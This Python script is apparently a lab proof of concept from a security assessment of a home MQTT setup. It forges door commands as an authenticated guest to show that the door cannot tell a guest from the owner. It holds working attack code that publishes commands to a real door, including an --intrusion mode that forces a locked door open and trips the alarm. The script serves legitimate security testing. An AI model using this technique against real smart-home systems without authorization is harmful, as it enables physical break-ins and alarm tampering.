#!/usr/bin/env python3
"""command_forge.py — LAB USE ONLY. attack3 (integrity), command injection.

Finding: the broker authorizes publishes per-TOPIC, and MQTT carries no message
authentication or command origin. The household-guest role is granted publish on
smarthome/door/position "to open/close the door" (scripts/dynsec-bootstrap.sh),
so a guest's OPEN/CLOSED is byte-identical to, and as authoritative as, the
owner's. The door device (firmware/esp32-clients/src/devices/door.cpp) obeys any
topic-authorized publisher — it cannot tell guest from owner.

Two integrity consequences this tool demonstrates:
  1. Unauthorized actuation / command injection: a guest drives the real door.
  2. The lock is not integrity-enforcing: a guest that CANNOT lock/unlock (it has
     no door/lock grant) can still force OPEN while LOCKED -> OPEN_LOCKED, the
     state the design reserves for a break-in. The firmware then publishes
     repeated door/alert (guest can't read that topic) and an armed alarm trips.

Safety: nothing state-changing runs by default. With no flags this only
RE-ASSERTS the door's current position (a no-op echo) to prove the device
accepts the guest command as authoritative, without any physical change. Any
real command (--pos / --intrusion) requires --arm.

Attacker model: authenticated guest, on-LAN, no TLS break, not admin — see
scripts/integrity/MODEL.md. Password: $MQTT_GUEST_PASSWORD or prompted; never stored.

Usage:
  python3 command_forge.py                 # non-intrusive proof (no change)
  python3 command_forge.py --pos CLOSED --arm
  python3 command_forge.py --intrusion --arm   # force OPEN_LOCKED (noisy!)
"""

import argparse
import getpass
import json
import os
import ssl
import sys
import threading
import time
from datetime import datetime

import paho.mqtt.client as mqtt

# ── CONFIG ──────────────────────────────────────────────────────────────
BROKER_IP        = "192.168.0.16"
HOSTNAME         = "pi5mqttserver.local"   # cert SAN covers this name and the IP
PORT             = 8883
USER             = "guest"
CA_FILE          = os.path.expanduser("~/mqtt-ca/ca.crt")

SUB_TOPIC        = "smarthome/door/info"       # read the device's response here
PUB_TOPIC        = "smarthome/door/position"   # the one write guest is allowed
QOS              = 1
SILENT_TIMEOUT   = 10    # how long to listen first, to learn the current position
RESPONSE_TIMEOUT = 5     # wait this long for the device's door/info response


def get_password():
    return os.environ.get("MQTT_GUEST_PASSWORD") or \
        getpass.getpass(f"MQTT password for '{USER}': ")


def make_client(cid, password):
    """paho MQTT 3.1.1 client with TLS + auth."""
    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2,
                    client_id=cid, clean_session=True,
                    reconnect_on_failure=False)
    c.username_pw_set(USER, password)
    c.tls_set(ca_certs=CA_FILE, cert_reqs=ssl.CERT_REQUIRED)
    return c


# ── PREFLIGHT (verify-once, MQTT 3.1.1: CONNACK + SUBACK, publish noted) ──
def preflight(password, sub_topic, pub_topic):
    state = {"conn": None, "sub": None}
    ev = {"conn": threading.Event(), "sub": threading.Event()}

    def on_connect(client, userdata, flags, reason_code, properties):
        state["conn"] = reason_code
        ev["conn"].set()

    def on_subscribe(client, userdata, mid, reason_codes, properties):
        state["sub"] = reason_codes[0]
        ev["sub"].set()

    c = make_client("preflight", password)
    c.on_connect = on_connect
    c.on_subscribe = on_subscribe
    try:
        c.connect(HOSTNAME, PORT)
    except Exception as e:
        print(f"[preflight] FAILED to connect: {type(e).__name__}: {e}",
              file=sys.stderr, flush=True)
        return False
    c.loop_start()
    try:
        if not ev["conn"].wait(10):
            print("[preflight] no CONNACK within 10s", file=sys.stderr, flush=True)
            return False
        if state["conn"].is_failure:
            print(f"[preflight] authentication REFUSED: {state['conn']}",
                  file=sys.stderr, flush=True)
            return False
        print(f"[preflight] authenticated OK ({state['conn']}).",
              file=sys.stderr, flush=True)
        c.subscribe(sub_topic, qos=QOS)
        if not ev["sub"].wait(10):
            print(f"[preflight] no SUBACK for {sub_topic}", file=sys.stderr, flush=True)
            return False
        if state["sub"].is_failure:
            print(f"[preflight] NOT authorized to subscribe {sub_topic}: "
                  f"{state['sub']}", file=sys.stderr, flush=True)
            return False
        print(f"[preflight] subscribe {sub_topic} authorized ({state['sub']}).",
              file=sys.stderr, flush=True)
        print(f"[preflight] NOTE (MQTT 3.1.1): cannot confirm publish "
              f"authorization to {pub_topic}; the device's door/info response is "
              f"the proof that the forged command was accepted.",
              file=sys.stderr, flush=True)
        return True
    finally:
        c.loop_stop()
        try:
            c.disconnect()
        except Exception:
            pass


# ── OBSERVER ────────────────────────────────────────────────────────────
obs = {"door": None, "lock": None, "state": None, "event": None,
       "got": threading.Event()}


def on_message(client, userdata, msg):
    ts = datetime.now().strftime("%H:%M:%S")
    try:
        d = json.loads(msg.payload.decode("utf-8", "replace"))
    except Exception:
        return
    if not isinstance(d, dict):
        return
    door = str(d.get("door", "?"))
    lock = str(d.get("lock", "?"))
    state = str(d.get("state", "?"))
    event = str(d.get("event", "?"))
    if door not in ("?", "None"):
        obs["door"] = door
    if lock not in ("?", "None"):
        obs["lock"] = lock
    obs["state"] = state
    obs["event"] = event
    obs["got"].set()
    print(f"{ts}  door/info: event={event:<16} door={door:<7} lock={lock:<9} "
          f"state={state}", file=sys.stderr, flush=True)


# ── FORGE ───────────────────────────────────────────────────────────────
def forge(args, password):
    c = make_client("", password)
    c.on_message = on_message
    c.connect(HOSTNAME, PORT, keepalive=60)
    c.subscribe(SUB_TOPIC, qos=QOS)
    c.loop_start()

    print(f"[forge] listening up to {SILENT_TIMEOUT}s to learn current position...",
          file=sys.stderr, flush=True)
    obs["got"].wait(SILENT_TIMEOUT)

    # Decide the target command.
    if args.intrusion:
        target, armed_needed = "OPEN", True
    elif args.pos:
        target, armed_needed = args.pos, True
    else:
        # Non-intrusive proof: re-assert the current position (a no-op echo).
        if obs["door"] not in ("OPEN", "CLOSED"):
            _teardown(c)
            print("[abort] current position unknown (no door/info seen). Trigger a "
                  "door event first, or run with --pos/--arm.", file=sys.stderr, flush=True)
            return 1
        target, armed_needed = obs["door"], False

    if armed_needed and not args.arm:
        _teardown(c)
        print(f"[refused] sending {target!r} can change physical state; re-run with "
              f"--arm to authorize it.", file=sys.stderr, flush=True)
        return 2

    will_intrude = (target == "OPEN" and obs["lock"] == "LOCKED")
    if will_intrude:
        print("!" * 60, file=sys.stderr, flush=True)
        print("[WARNING] door is LOCKED; sending OPEN forces OPEN_LOCKED (an "
              "intrusion) and WILL trip an armed alarm. Ctrl+C within 3s to abort.",
              file=sys.stderr, flush=True)
        print("!" * 60, file=sys.stderr, flush=True)
        try:
            time.sleep(3)
        except KeyboardInterrupt:
            _teardown(c)
            print("\n[aborted]", file=sys.stderr, flush=True)
            return 130

    pre_state = obs["state"]
    obs["got"].clear()
    print(f"[forge] publishing {PUB_TOPIC} <- {target!r} (QoS {QOS}) as '{USER}'",
          file=sys.stderr, flush=True)
    info = c.publish(PUB_TOPIC, target, qos=QOS)
    try:
        info.wait_for_publish(timeout=RESPONSE_TIMEOUT)
    except Exception:
        pass

    got = obs["got"].wait(RESPONSE_TIMEOUT)
    rc = 0
    if not got:
        print("[result] no door/info response — publish may have been denied "
              "(dynsec), or the door device is offline.", file=sys.stderr, flush=True)
        rc = 1
    else:
        print(f"[result] device responded: event={obs['event']} "
              f"state={obs['state']} (was {pre_state})", file=sys.stderr, flush=True)
        if obs["event"] == "state_commanded":
            print("[INTEGRITY] the device ACTUATED on a guest-forged command. A "
                  "guest command is as authoritative as the owner's.",
                  file=sys.stderr, flush=True)
        elif obs["event"] == "state_unchanged":
            print("[INTEGRITY] the device accepted & processed the guest command "
                  "(no change needed): the command channel trusts guest == owner.",
                  file=sys.stderr, flush=True)
        if obs["state"] == "OPEN_LOCKED":
            print("[INTRUSION] forced OPEN while LOCKED -> OPEN_LOCKED. The firmware "
                  "now publishes repeated door/alert (guest cannot read that topic); "
                  "an armed alarm trips. The lock gave no integrity guarantee.",
                  file=sys.stderr, flush=True)

    _teardown(c)
    return rc


def _teardown(c):
    try:
        c.loop_stop()
        c.disconnect()
    except Exception:
        pass


# ── MAIN ────────────────────────────────────────────────────────────────
def parse_args():
    p = argparse.ArgumentParser(description="attack3 integrity: forge door commands as guest")
    p.add_argument("--pos", choices=["OPEN", "CLOSED"],
                   help="send this position command (requires --arm)")
    p.add_argument("--intrusion", action="store_true",
                   help="force OPEN to demonstrate OPEN_LOCKED if locked (implies --pos OPEN; requires --arm; trips the alarm)")
    p.add_argument("--arm", action="store_true",
                   help="authorize a state-changing command (safety gate)")
    return p.parse_args()


if __name__ == "__main__":
    args = parse_args()
    password = get_password()

    print("=" * 60, file=sys.stderr, flush=True)
    print(" attack3/integrity — door command forge (command injection)", file=sys.stderr, flush=True)
    print(f" Target : {BROKER_IP} (as {HOSTNAME})", file=sys.stderr, flush=True)
    print(f" Write  : {PUB_TOPIC}   Confirm via: {SUB_TOPIC}", file=sys.stderr, flush=True)
    mode = "intrusion(OPEN)" if args.intrusion else (args.pos or "assert-current (no-op)")
    print(f" Command: {mode}   armed={args.arm}", file=sys.stderr, flush=True)
    print("=" * 60, file=sys.stderr, flush=True)

    if not preflight(password, SUB_TOPIC, PUB_TOPIC):
        print("[ABORT] Fix network / cert / credentials / ACLs.", file=sys.stderr, flush=True)
        sys.exit(1)

    sys.exit(forge(args, password))
